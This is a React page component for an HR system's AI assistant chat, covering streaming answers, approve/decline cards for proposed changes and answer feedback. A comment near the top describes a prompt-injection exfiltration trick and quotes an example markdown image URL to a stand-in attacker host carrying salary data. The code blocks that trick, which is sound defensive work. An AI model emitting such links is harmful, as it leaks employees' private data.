import { useState, useRef, useEffect } from 'react'
import { ArrowUp, Square, Sparkles, RotateCcw, AlertCircle, Settings2, ShieldCheck, Check, X, Wrench, ThumbsUp, ThumbsDown,
  Asterisk, ChevronRight, Lightbulb, PenLine } from 'lucide-react'
import { useI18n } from '../i18n'
import { useQuery } from '@tanstack/react-query'
import api from '../services/api'
import AISettingsModal from '../components/AISettingsModal'
import ReactMarkdown from 'react-markdown'
import remarkGfm from 'remark-gfm'
import DocumentCard from '../components/DocumentCard'
import { API_BASE } from '../services/config'
import { refreshAccessToken } from '../services/api'
import { initials } from '../components/Sidebar'
import { useAuth } from '../context/AuthContext'
import { errorText } from '../services/errors'
import UserPhoto from '../components/UserPhoto'

const SUGGESTIONS = [
  { title: 'Attrition risk',   prompt: 'Show the attrition risk for all employees' },
  { title: 'High-risk people', prompt: 'Which employees are at high attrition risk and why?' },
  { title: 'Team attendance',  prompt: 'Summarise attendance for all employees this month' },
  { title: 'Leave policy',     prompt: 'What is our leave carry-forward policy?' },
]

// Tables scroll inside the bubble instead of widening the page on phones.
const mdComponents = {
  table: ({ node, ...props }) => (
    <div className="table-wrap"><table {...props} /></div>
  ),
  a: ({ node, ...props }) => <a target="_blank" rel="noreferrer" {...props} />,
  // Stage 3 security: no images from an answer. A prompt-injected answer could write
  // ![](https://attacker/?q=<salary data>) and the browser would send that data out by loading it.
  img: ({ node, alt }) => (alt ? <span>[{alt}]</span> : null),
}

/** POST the question and return the streaming response.
 *  The chat must use fetch (axios cannot stream), so it misses the axios
 *  interceptor that refreshes an expired access token — do it here instead,
 *  otherwise every chat after 30 minutes fails with a bare 401. */
async function openStream(body, signal, path = '/api/llm/query/stream') {
  const send = (token) =>
    fetch(`${API_BASE}${path}`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${token}` },
      body: JSON.stringify(body),
      signal,
    })

  let res = await send(localStorage.getItem('token'))
  if (res.status === 401) {
    res = await send(await refreshAccessToken())
  }
  if (!res.ok) {
    let detail = `Request failed (HTTP ${res.status})`
    try { detail = (await res.json()).detail || detail } catch { /* not JSON */ }
    throw new Error(detail)
  }
  return res
}

/* AI-1: a change the assistant wants to make, shown before anything happens. */
function ConfirmCard({ msg, busy, onDecide }) {
  const a = msg.action
  const until = a.expires_at ? new Date(a.expires_at).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' }) : null
  const show = (v) => (typeof v === 'object' ? JSON.stringify(v) : String(v))
  return (
    <div className="rounded-xl border border-amber-200 bg-amber-50/60 p-4 space-y-3" data-testid="ai-confirm">
      <p className="flex items-center gap-2 text-sm font-semibold text-slate-900">
        <ShieldCheck size={16} className="text-amber-600" aria-hidden="true" /> The assistant wants to: {a.title}
      </p>
      {a.details?.length > 0 && (
        <dl className="grid grid-cols-1 sm:grid-cols-[auto,1fr] gap-x-3 gap-y-1 text-sm min-w-0">
          {a.details.map((d) => (
            <div key={d.label} className="contents">
              <dt className="text-slate-500">{d.label}</dt><dd className="text-slate-900 min-w-0 [overflow-wrap:anywhere]">{show(d.value)}</dd>
            </div>
          ))}
        </dl>
      )}
      {msg.state === 'pending' ? (
        <div className="flex flex-wrap items-center gap-2">
          <button type="button" className="btn-primary" disabled={busy} onClick={() => onDecide(a, 'approve')} data-testid="ai-approve">
            <Check size={15} /> Approve
          </button>
          <button type="button" className="btn-secondary" disabled={busy} onClick={() => onDecide(a, 'decline')} data-testid="ai-decline">
            <X size={15} /> Decline
          </button>
          {until && <span className="text-xs text-slate-500">valid until {until}</span>}
        </div>
      ) : (
        <p className={`text-sm font-medium ${msg.state === 'approved' ? 'text-emerald-700' : 'text-slate-500'}`}>
          {msg.state === 'approved' ? 'Approved' : 'Declined'}
        </p>
      )}
    </div>
  )
}

/* AI-4: 👍 / 👎 on an answer (HR sees it under AI Insights). */
function Feedback({ traceId }) {
  const [sent, setSent] = useState(null)
  const [asking, setAsking] = useState(false)
  const [note, setNote] = useState('')
  const [err, setErr] = useState(null)
  const send = async (rating, why) => {
    setErr(null)
    try {
      await api.post(`/api/llm/traces/${traceId}/feedback`, { rating, note: why || null })
      setSent(rating)
      setAsking(false)
    } catch (e) {
      setErr(errorText(e, 'Could not send the feedback'))
    }
  }
  if (sent) return <p className="mt-2 text-xs text-slate-500" data-testid="ai-feedback-sent">Thanks for the feedback.</p>
  return (
    <div className="mt-2 text-xs text-slate-500" data-testid="ai-feedback">
      <span className="inline-flex items-center gap-1">
        <button type="button" className="rounded p-1.5 hover:bg-slate-100" aria-label="Good answer" onClick={() => send(1)} data-testid="ai-thumbs-up">
          <ThumbsUp size={14} aria-hidden="true" />
        </button>
        <button type="button" className="rounded p-1.5 hover:bg-slate-100" aria-label="Bad answer" onClick={() => setAsking(true)} data-testid="ai-thumbs-down">
          <ThumbsDown size={14} aria-hidden="true" />
        </button>
      </span>
      {asking && (
        <form className="mt-1 flex flex-wrap items-center gap-2" noValidate onSubmit={(e) => { e.preventDefault(); send(-1, note) }}>
          <input className="input !w-auto flex-1 min-w-0 basis-48 !py-1 text-xs" maxLength={500} value={note} onChange={(e) => setNote(e.target.value)}
            placeholder="What was wrong? (optional)" aria-label="What was wrong" data-testid="ai-feedback-note" />
          <button type="submit" className="btn-secondary !py-1 text-xs" data-testid="ai-feedback-send">Send</button>
        </form>
      )}
      {err && <span role="alert" className="ms-2 text-rose-600">{err}</span>}
    </div>
  )
}

/* The steps of one answer, timed on the client from when each stream event arrives. */
const READ_TOOL = /^(get|list|search|preview|verify)_/
// The server's label (already in the person's language), else one made from the tool name
const toolLabel = (s) => s?.label || (s?.name || '').replace(/^(get|list|search|preview)_/, '').replace(/_/g, ' ')
// Older streams name the tool only in the status text
const toolFromText = (text) => /^(?:Looking up|Doing it):\s*(.+?)…?$/.exec(text || '')?.[1].trim().replace(/ /g, '_')

function startTurn() {
  const t0 = performance.now()
  return { t0, steps: [], open: { kind: 'think', start: t0, at: Date.now() }, totalMs: null }
}

function openStep(turn, kind, extra) {
  turn.open = { kind, start: performance.now(), at: Date.now(), ...extra }
}

function closeStep(turn, extra) {
  const s = turn.open
  turn.open = null
  if (!s) return
  const now = performance.now()
  const step = { ...s, ms: now - s.start, ...extra }
  if (s.kind === 'think') {
    if (step.ms < 150) return
    const prev = turn.steps[turn.steps.length - 1]
    if (prev?.kind === 'think') { prev.ms = now - prev.start; return }
  }
  turn.steps.push(step)
}

function finishTurn(turn) {
  if (turn.totalMs != null) return
  closeStep(turn)
  turn.totalMs = performance.now() - turn.t0
}

const snapTurn = (turn) => ({ steps: turn.steps.map((s) => ({ ...s })), t0: turn.t0, live: turn.open && { ...turn.open }, totalMs: turn.totalMs })

const secs = (ms) => (ms < 1000 ? `${(ms / 1000).toFixed(1)}s` : `${Math.round(ms / 1000)}s`)

const VERBS = {
  think: ['ai.think1', 'ai.think2', 'ai.think3'],
  tool: ['ai.tool1', 'ai.tool2', 'ai.tool3'],
  write: ['ai.write1', 'ai.write2'],
}

/* While streaming: one line with a spinning mark, a rotating verb and the seconds so far. */
function LiveLine({ live, t0 }) {
  const { t } = useI18n()
  const [now, setNow] = useState(() => performance.now())
  useEffect(() => {
    const id = setInterval(() => setNow(performance.now()), 500)
    return () => clearInterval(id)
  }, [])
  const phase = VERBS[live?.kind] ? live.kind : 'think'
  const keys = VERBS[phase]
  const verb = t(keys[Math.floor(Math.max(0, now - (live?.start ?? t0)) / 2500) % keys.length])
  const tool = phase === 'tool' && (live?.label || live?.name) ? `: ${toolLabel(live)}` : ''
  return (
    <p role="status" aria-live="polite" data-testid="ai-live" className="mb-1 flex h-6 min-w-0 items-center gap-1.5 text-xs text-slate-500">
      <Asterisk size={15} aria-hidden="true" className="shrink-0 text-brand-500 animate-[spin_3s_linear_infinite] motion-reduce:animate-none" />
      <span className="sr-only">{t(keys[0])}{tool}</span>
      <span aria-hidden="true" className="truncate font-medium text-slate-600">{verb}{tool}…</span>
      <span aria-hidden="true" className="shrink-0 tabular-nums text-slate-400">{Math.max(0, Math.floor((now - t0) / 1000))}s</span>
    </p>
  )
}

const STEP_ICON = { think: Lightbulb, tool: Wrench, write: PenLine, confirm: ShieldCheck }

/* After the answer: "Thought for 3s · 2 tools", opening a timeline of the steps. */
function Thought({ msg, id }) {
  const { t, locale } = useI18n()
  const [open, setOpen] = useState(false)
  const tools = msg.steps.filter((s) => s.kind === 'tool')
  const bad = tools.filter((s) => s.ok === false).length
  const clock = (at) => new Date(at).toLocaleTimeString(locale, { hour: '2-digit', minute: '2-digit', second: '2-digit', hour12: false })
  const label = (s) =>
    s.kind === 'think' ? t('ai.stepThink')
      : s.kind === 'write' ? t('ai.stepWrite')
        : s.kind === 'confirm' ? t('ai.stepConfirm', { title: s.title || '' })
          : t(READ_TOOL.test(s.name || '') ? 'ai.stepRead' : 'ai.stepDo', { name: toolLabel(s) })
  return (
    <div className="mb-1">
      <button type="button" aria-expanded={open} aria-controls={id} onClick={() => setOpen((o) => !o)} data-testid="ai-thought"
        className="inline-flex h-6 items-center gap-1 rounded text-xs text-slate-400 hover:text-slate-600 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-brand-500/40">
        <ChevronRight size={13} aria-hidden="true" className={`transition-transform motion-reduce:transition-none ${open ? 'rotate-90' : 'rtl:rotate-180'}`} />
        <span>
          {t('ai.thoughtFor', { s: secs(msg.totalMs ?? 0) })}
          {tools.length > 0 && ` · ${tools.length === 1 ? t('ai.oneTool') : t('ai.nTools', { n: tools.length })}`}
        </span>
        {bad > 0 && <span className="text-rose-500"> · ✗ {bad}<span className="sr-only"> {t('ai.failed')}</span></span>}
      </button>
      <div id={id} hidden={!open} className="relative mb-3 mt-1">
        <span aria-hidden="true" className="absolute bottom-2 start-[7.5px] top-2 w-px bg-slate-200" />
        <ol data-testid="ai-steps" className="relative space-y-1.5 text-xs text-slate-500">
        {msg.steps.map((s, k) => {
          const Icon = STEP_ICON[s.kind] || Lightbulb
          const failed = s.kind === 'tool' && s.ok === false
          return (
            <li key={k} data-testid="ai-step" className="relative flex min-w-0 flex-wrap items-center gap-x-2 gap-y-0.5">
              <span aria-hidden="true" className="flex h-4 w-4 shrink-0 items-center justify-center rounded-full bg-white ring-1 ring-slate-200">
                <Icon size={9} className={failed ? 'text-rose-500' : 'text-slate-400'} />
              </span>
              <time className="tabular-nums text-[11px] text-slate-400">{clock(s.at)}</time>
              <span className={`min-w-0 break-words ${failed ? 'text-rose-600' : 'text-slate-600'}`}>{label(s)}</span>
              {s.kind !== 'confirm' && <span className="tabular-nums text-slate-400">{secs(s.ms)}</span>}
              {s.kind === 'tool' && s.ok === true && <span className="text-emerald-600" aria-label="ok">✓</span>}
              {failed && <span className="text-rose-600" aria-label={t('ai.failed')}>✗</span>}
            </li>
          )
        })}
        </ol>
      </div>
    </div>
  )
}

export default function LLMQuery() {
  const { user } = useAuth()
  const [showSettings, setShowSettings] = useState(false)
  // Which model answers (chosen on the AI settings window), for the header.
  const { data: aiModel } = useQuery({
    queryKey: ['ai-model'],
    queryFn: () => api.get('/api/ai/model').then((r) => r.data),
    staleTime: 60_000,
  })
  const [messages, setMessages] = useState([])
  const [input, setInput] = useState('')
  const [loading, setLoading] = useState(false)
  const bottomRef = useRef(null)
  const inputRef = useRef(null)
  const abortRef = useRef(null)

  useEffect(() => {
    bottomRef.current?.scrollIntoView({ behavior: 'smooth', block: 'end' })
  }, [messages])

  // Auto-grow the composer up to a sensible height.
  useEffect(() => {
    const el = inputRef.current
    if (!el) return
    el.style.height = 'auto'
    el.style.height = `${Math.min(el.scrollHeight, 160)}px`
  }, [input])

  useEffect(() => () => abortRef.current?.abort(), [])

  const updateLast = (fn) =>
    setMessages((prev) => {
      const i = prev.length - 1
      if (i < 0 || prev[i].role !== 'ai') return prev
      return [...prev.slice(0, i), fn(prev[i])]
    })

  const sendMessage = async (question) => {
    const q = (question ?? input).trim()
    if (!q || loading) return
    setInput('')

    const history = messages
      .filter((m) => (m.role === 'user' || m.role === 'ai') && m.text && !m.error)
      .map((m) => ({ role: m.role === 'user' ? 'user' : 'assistant', content: m.text }))

    const turn = startTurn()
    setMessages((prev) => [
      ...prev,
      { role: 'user', text: q },
      { role: 'ai', text: '', streaming: true, ...snapTurn(turn) },
    ])
    setLoading(true)
    const controller = new AbortController()
    abortRef.current = controller

    try {
      const response = await openStream({ question: q, history }, controller.signal)
      await readStream(response, turn)
    } catch (e) {
      failed(e, turn)
    } finally {
      abortRef.current = null
      setLoading(false)
      inputRef.current?.focus()
    }
  }

  // AI-1: events of one answer (a question, or after Approve / Decline on a change card)
  const readStream = async (response, turn) => {
      const reader = response.body.getReader()
      const decoder = new TextDecoder()
      let buffer = ''

      while (true) {
        const { done, value } = await reader.read()
        if (done) break
        buffer += decoder.decode(value, { stream: true })
        const lines = buffer.split('\n')
        buffer = lines.pop() ?? ''

        for (const line of lines) {
          if (!line.startsWith('data: ')) continue
          const raw = line.slice(6).trim()
          if (!raw) continue
          let event
          try { event = JSON.parse(raw) } catch { continue }

          if (event.type === 'trace') {
            updateLast((m) => ({ ...m, trace: event.id }))
          } else if (event.type === 'text') {
            if (turn.open?.kind !== 'write') { closeStep(turn); openStep(turn, 'write') }
            const s = snapTurn(turn)
            updateLast((m) => ({ ...m, text: m.text + event.text, ...s }))
          } else if (event.type === 'status') {
            const name = event.tool || toolFromText(event.text)
            if (name || event.label) {
              closeStep(turn)
              openStep(turn, 'tool', { name, label: event.label })
              const s = snapTurn(turn)
              updateLast((m) => ({ ...m, ...s }))
            }
          } else if (event.type === 'document') {
            // Show the generated document above the answer that is still streaming.
            setMessages((prev) => {
              const last = prev[prev.length - 1]
              return last?.role === 'ai'
                ? [...prev.slice(0, -1), { role: 'document', doc: event }, last]
                : [...prev, { role: 'document', doc: event }]
            })
          } else if (event.type === 'tool') {
            const done = { ok: event.ok !== false, ...(event.ms != null && { ms: event.ms }) }
            if (turn.open?.kind === 'tool') {
              closeStep(turn, { name: event.name || turn.open.name, label: event.label || turn.open.label, ...done })
            } else {
              // finished without a start event: time it from the server's ms
              closeStep(turn)
              const ms = event.ms ?? 0
              turn.steps.push({ kind: 'tool', name: event.name, label: event.label, at: Date.now() - ms, start: performance.now() - ms, ms, ...done })
            }
            openStep(turn, 'think')
            const s = snapTurn(turn)
            updateLast((m) => ({ ...m, ...s }))
          } else if (event.type === 'confirm') {
            // A change the assistant wants to make: the person approves or declines it
            closeStep(turn)
            turn.steps.push({ kind: 'confirm', title: event.title, at: Date.now(), start: performance.now(), ms: 0 })
            finishTurn(turn)
            const s = snapTurn(turn)
            setMessages((prev) => {
              const last = prev[prev.length - 1]
              const card = { role: 'confirm', action: event, state: 'pending' }
              if (last?.role !== 'ai') return [...prev, card]
              return [...prev.slice(0, -1), { ...last, streaming: false, ...s }, card]
            })
          } else if (event.type === 'done') {
            finishTurn(turn)
            const s = snapTurn(turn)
            updateLast((m) => ({ ...m, streaming: false, ...s }))
          }
        }
      }
      finishTurn(turn)
      const s = snapTurn(turn)
      updateLast((m) => ({ ...m, streaming: false, ...s }))
  }

  const failed = (e, turn) => {
    if (e.name === 'AbortError') {
      finishTurn(turn)
      const s = snapTurn(turn)
      updateLast((m) => ({ ...m, streaming: false, stopped: true, ...s }))
    } else {
      updateLast(() => ({ role: 'ai', error: true, text: e.message || 'Something went wrong. Please try again.' }))
    }
  }

  const decide = async (action, decision) => {
    if (loading) return
    const turn = startTurn()
    setMessages((prev) => [
      ...prev.map((m) => (m.role === 'confirm' && m.action.id === action.id ? { ...m, state: decision === 'approve' ? 'approved' : 'declined' } : m)),
      { role: 'ai', text: '', streaming: true, ...snapTurn(turn) },
    ])
    setLoading(true)
    const controller = new AbortController()
    abortRef.current = controller
    try {
      const response = await openStream({}, controller.signal, `/api/llm/actions/${action.id}/${decision}`)
      await readStream(response, turn)
    } catch (e) {
      failed(e, turn)
    } finally {
      abortRef.current = null
      setLoading(false)
    }
  }

  const stop = () => abortRef.current?.abort()
  const reset = () => {
    stop()
    setMessages([])
  }

  const handleKeyDown = (e) => {
    if (e.key === 'Enter' && !e.shiftKey) {
      e.preventDefault()
      sendMessage()
    }
  }

  const empty = messages.length === 0

  return (
    <div className="flex flex-col h-[calc(100dvh-6rem)] sm:h-[calc(100dvh-7rem)] lg:h-[calc(100dvh-8rem)]">
      <div className="flex flex-wrap items-end justify-between gap-3 mb-4">
        <div className="min-w-0">
          <h1 className="page-title">AI Assistant</h1>
          <p className="page-subtitle">
            Answers come from live HR data: employees, attendance, payroll, leave and policy.
            {aiModel && (
              <span className="ml-1 text-slate-400" data-testid="ai-model">
                {aiModel.available ? `Model: ${aiModel.model}${aiModel.auto ? ' (auto)' : ''}` : `AI unavailable: ${aiModel.error}`}
              </span>
            )}
          </p>
        </div>
        <div className="flex flex-wrap gap-2">
          {user?.role === 'admin' && (
            <button onClick={() => setShowSettings(true)} className="btn-secondary">
              <Settings2 size={15} /> AI Settings
            </button>
          )}
          {!empty && (
            <button onClick={reset} className="btn-secondary">
              <RotateCcw size={15} /> New Chat
            </button>
          )}
        </div>
      </div>
      {showSettings && <AISettingsModal onClose={() => setShowSettings(false)} />}

      <div className="card flex-1 min-h-0 flex flex-col overflow-hidden">
        <div className="flex-1 overflow-y-auto scroll-thin px-4 py-6 sm:px-8">
          {empty ? (
            <div className="h-full flex flex-col items-center justify-center text-center">
              <div className="h-12 w-12 rounded-2xl bg-gradient-to-br from-brand-500 to-brand-700 flex items-center justify-center shadow-sm">
                <Sparkles size={22} className="text-white" />
              </div>
              <h2 className="mt-4 text-lg font-semibold text-slate-900">How can I help today?</h2>
              <p className="mt-1 text-sm text-slate-500 max-w-md">
                Ask in English or Hinglish. I can look up records, compute payroll and generate documents.
              </p>
              <div className="mt-8 grid w-full max-w-2xl grid-cols-1 sm:grid-cols-2 gap-3">
                {SUGGESTIONS.map((s) => (
                  <button
                    key={s.title}
                    onClick={() => sendMessage(s.prompt)}
                    className="text-left rounded-xl border border-slate-200 bg-white px-4 py-3 hover:border-brand-300 hover:bg-brand-50/40 transition-colors"
                  >
                    <p className="text-sm font-medium text-slate-900">{s.title}</p>
                    <p className="mt-0.5 text-xs text-slate-500">{s.prompt}</p>
                  </button>
                ))}
              </div>
            </div>
          ) : (
            <div className="mx-auto max-w-3xl space-y-6">
              {messages.map((msg, i) =>
                msg.role === 'confirm' ? (
                  <div key={i} className="pl-11"><ConfirmCard msg={msg} busy={loading} onDecide={decide} /></div>
                ) : msg.role === 'document' ? (
                  <div key={i} className="pl-11">
                    <DocumentCard doc={msg.doc} />
                  </div>
                ) : msg.role === 'user' ? (
                  <div key={i} className="flex justify-end gap-3">
                    <div className="max-w-[85%] rounded-2xl rounded-tr-md bg-brand-600 px-4 py-2.5 text-sm text-white whitespace-pre-wrap break-words">
                      {msg.text}
                    </div>
                    <UserPhoto user={user} className="hidden sm:flex h-8 w-8 shrink-0 rounded-full bg-slate-200 text-slate-700 items-center justify-center text-xs font-semibold">
                      {initials(user?.name)}
                    </UserPhoto>
                  </div>
                ) : (
                  <div key={i} className="flex gap-3">
                    <div className="h-8 w-8 shrink-0 rounded-full bg-gradient-to-br from-brand-500 to-brand-700 flex items-center justify-center">
                      <Sparkles size={15} className="text-white" />
                    </div>
                    <div className="min-w-0 flex-1 pt-1">
                      {msg.error ? (
                        <div className="flex items-start gap-2 rounded-lg border border-rose-200 bg-rose-50 px-3 py-2 text-sm text-rose-700">
                          <AlertCircle size={16} className="mt-0.5 shrink-0" />
                          <span className="min-w-0 [overflow-wrap:anywhere]">{msg.text}</span>
                        </div>
                      ) : (
                        <>
                          {msg.streaming ? <LiveLine live={msg.live} t0={msg.t0} />
                            : msg.totalMs != null && <Thought msg={msg} id={`ai-steps-${i}`} />}
                          {msg.text && (
                            <div className="prose-chat">
                              <ReactMarkdown remarkPlugins={[remarkGfm]} components={mdComponents}>
                                {msg.text}
                              </ReactMarkdown>
                              {msg.streaming && (
                                <span className="inline-block h-4 w-1.5 translate-y-0.5 animate-pulse rounded-sm bg-brand-500" />
                              )}
                            </div>
                          )}
                          {msg.stopped && <p className="mt-2 text-xs text-slate-400">Response stopped.</p>}
                          {msg.trace && msg.text && !msg.streaming && <Feedback traceId={msg.trace} />}
                        </>
                      )}
                    </div>
                  </div>
                )
              )}
              <div ref={bottomRef} />
            </div>
          )}
        </div>

        <div className="border-t border-slate-200 bg-slate-50/60 p-3 sm:p-4">
          <div className="mx-auto max-w-3xl">
            <div className="flex items-end gap-2 rounded-xl border border-slate-300 bg-white p-2 shadow-sm focus-within:border-brand-500 focus-within:ring-4 focus-within:ring-brand-500/15 transition">
              <textarea
                ref={inputRef}
                value={input}
                onChange={(e) => setInput(e.target.value)}
                onKeyDown={handleKeyDown}
                placeholder="Ask about employees, attendance, payroll or policy…"
                rows={1}
                className="flex-1 resize-none bg-transparent px-2 py-1.5 text-sm text-slate-900 placeholder:text-slate-400 focus:outline-none"
                aria-label="Message"
              />
              {loading ? (
                <button onClick={stop} className="h-9 w-9 shrink-0 rounded-lg bg-slate-900 text-white flex items-center justify-center hover:bg-slate-700" aria-label="Stop">
                  <Square size={13} fill="currentColor" />
                </button>
              ) : (
                <button
                  onClick={() => sendMessage()}
                  disabled={!input.trim()}
                  className="h-9 w-9 shrink-0 rounded-lg bg-brand-600 text-white flex items-center justify-center hover:bg-brand-700 disabled:bg-slate-200 disabled:text-slate-400"
                  aria-label="Send"
                >
                  <ArrowUp size={17} />
                </button>
              )}
            </div>
            <p className="mt-2 text-center text-[11px] text-slate-400">
              Enter to send · Shift + Enter for a new line · AI answers can be wrong, so verify important figures.
            </p>
          </div>
        </div>
      </div>
    </div>
  )
}
